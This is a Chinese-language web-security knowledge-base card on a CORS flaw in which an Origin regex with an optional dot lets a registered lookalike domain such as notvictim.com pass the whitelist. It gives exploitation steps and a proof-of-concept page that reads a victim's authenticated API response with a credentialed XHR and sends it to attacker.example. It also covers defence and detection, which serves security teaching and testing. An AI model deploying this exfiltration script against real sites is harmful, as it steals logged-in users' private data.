---
id: web-generic-cors-origin-regex-lookalike-domain-credentials-read
title: CORS Origin 正则点号可选缺陷（.*\.?victim\.com$）：注册以目标域名结尾的形似域名（eviltarget.com）通过白名单，带凭证跨域读取
type: scenario
domain: web
path: web/generic/cors
technique: cors-origin-regex-optional-dot-lookalike-domain-read
tags:
- cors
- misconfiguration
- origin
- regex
- lookalike-domain
- credentials
- data-exfiltration
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1429
  verified_at: '2026-12-20T15:13:58+08:00'
  notes: 已对照原文 3.4.3 节核对：Origin 正则点号可选（.*\.? 目标域名$）的缺陷、'? 只修饰点' 分解、Origin https://nottarget.local 命中示例均与原文一致；卡内 victim.com 可注册域名为现实化示例且已标注原文 target.local 示例；dedup 与 contains/通配类 CORS 卡不同链；无研究者姓名、无 DoS
url: /docs/web/generic/cors/web-generic-cors-origin-regex-lookalike-domain-credentials-read/
draft: false
kb_aliases:
- CORS 正则形似域名
- nottarget.local
- 后缀域名绕过 CORS
- 点号可选正则
- 注册同后缀域名
---

## 一句话结论

当服务端用正则 `^https?://.*\.?victim\.com$` 这类「任意前缀 + 可选点 + 目标域名字符串结尾」的表达式校验 Origin 时，`?` 只作用于那个字面量点，目标域名前并不要求点分隔符；攻击者只需注册一个以 `victim.com` 字符串结尾的可注册域名（目标 `target.local` 时原文示例 `https://nottarget.local`；现实中目标 `target.com` 可注册 `nottarget.com`/`eviltarget.com`），在其上托管页面并发起带凭证的跨域 XHR，响应 `Access-Control-Allow-Origin` 回显该 Origin 且可带 `Access-Control-Allow-Credentials: true`，即可读取受害者登录态数据。

## 原理

- 原文正则：`^https?://.*\.?target\.local$`。分解：`.*` 匹配除终止符外任意字符；`\.` 匹配一个点；`?` 只修饰「这个点」，表示零次或一次。因此 `target.local` 之前没有点也可以匹配——`https://nottarget.local` 命中正则。
- 攻击者注册一个以目标域名字符串结尾的域名（例：目标 `target.local` → 攻击者用 `nottarget.local`；目标 `victim.com` → `notvictim.com` 之类），把页面部署在该域上，页面真实 Origin 就是 `https://nottarget.local` 这种形式，服务端正则判定其为受信源并回显到 `Access-Control-Allow-Origin`。
- 浏览器只要求 ACAO 与发起页面的真实 Origin 完全一致即可放行响应；该 Origin 本来就是攻击者页面自己的源，所以带 Cookie 的跨域响应可被脚本读取（`withCredentials = true`）。
- 本质：白名单用「字符串后缀匹配」而不检查域名标签边界（点），把与目标域名共享后缀字符串的任意域名当成了受信域（与 `contains("victim.com")` 类缺陷同属字符串匹配边界问题）。
- 原文该节另说明其威胁模型：只要 origin 末尾包含目标域名即可绕过（`Origin: https://nottarget.local`）。

## 触发条件

- CORS 白名单用正则或字符串后缀匹配，且未要求目标域名前有点分隔（如 `.*\.?victim\.com$`）；
- 响应把请求 Origin 回显到 `Access-Control-Allow-Origin` 且 `Access-Control-Allow-Credentials: true`，接口返回敏感数据；
- 攻击者可注册「目标域名字符串作后缀」的可注册域名（目标 `victim.com` → `notvictim.com`）；
- Cookie 可跨站携带（`SameSite=None; Secure`），或攻击页可投放到同站上下文；预检（如有）放行所用方法与头。

## 利用步骤

1. 探测 Origin 校验实现：分别发送 `Origin: https://attacker.example`、`https://victim.com.attacker.example`、`https://notvictim.com` 等，观察 ACAO 是否回显该值及 ACAC 是否为 true。
2. 若白名单是「可选点 + 目标域名结尾」的正则（点前无边界要求），确定可注册的形似域名（如 `notvictim.com`）并注册、解析到攻击者服务器。
3. 在形似域名上托管页面，用 XHR/fetch 带凭证请求目标敏感接口，读取 `responseText`。
4. 外带数据到攻击者服务器；验证后停止。

## PoC

```text
# 目标正则: ^https?://.*\.?target\.local$
# 命中:      Origin: https://nottarget.local      （target.local 之前没有点也会匹配）
# 未命中示例: Origin: https://www.target.local.example.com（后缀不同）
```

```html
<!-- 托管在形似域名 https://notvictim.com/ 上的页面 -->
<script>
var req = new XMLHttpRequest();
req.onload = function () {
  new Image().src = 'https://attacker.example/log?d=' + encodeURIComponent(this.responseText);
};
req.open('GET', 'https://www.victim.com/api/private-data', true);
req.withCredentials = true;   // 服务器回显 ACAO=https://notvictim.com 且 ACAC: true
req.send();
</script>
```

## 变体与关联

- [[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]（`contains("victim.com")` → `victim.com.attacker.com` 前置域名通配；本卡是后缀形似域名 + 正则点号可选）
- [[web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass]]（postMessage Origin 正则未按域名标签边界匹配，注册形似域名绕过）
- [[web-generic-open-redirect-whitelist-substring-lookalike-domain]]（开放重定向白名单子串缺陷，同类的字符串匹配边界问题）
- 变体：`startsWith("https://victim.com")` → `https://victim.com.attacker.com`；大小写、尾点（`victim.com.`）等规范化差异。

## 检测与防御

- 防御：Origin 用完整 scheme+host+port 的精确字符串白名单比对，不用正则/contains/endsWith；必须用正则时要求域名标签边界（`(^|\.)` 或 `//` 之后）并锚定结尾、转义所有点。
- 检测：审计 CORS 配置代码中 Origin 的匹配写法；用后缀形似域名逐个探测 ACAO 是否被回显。
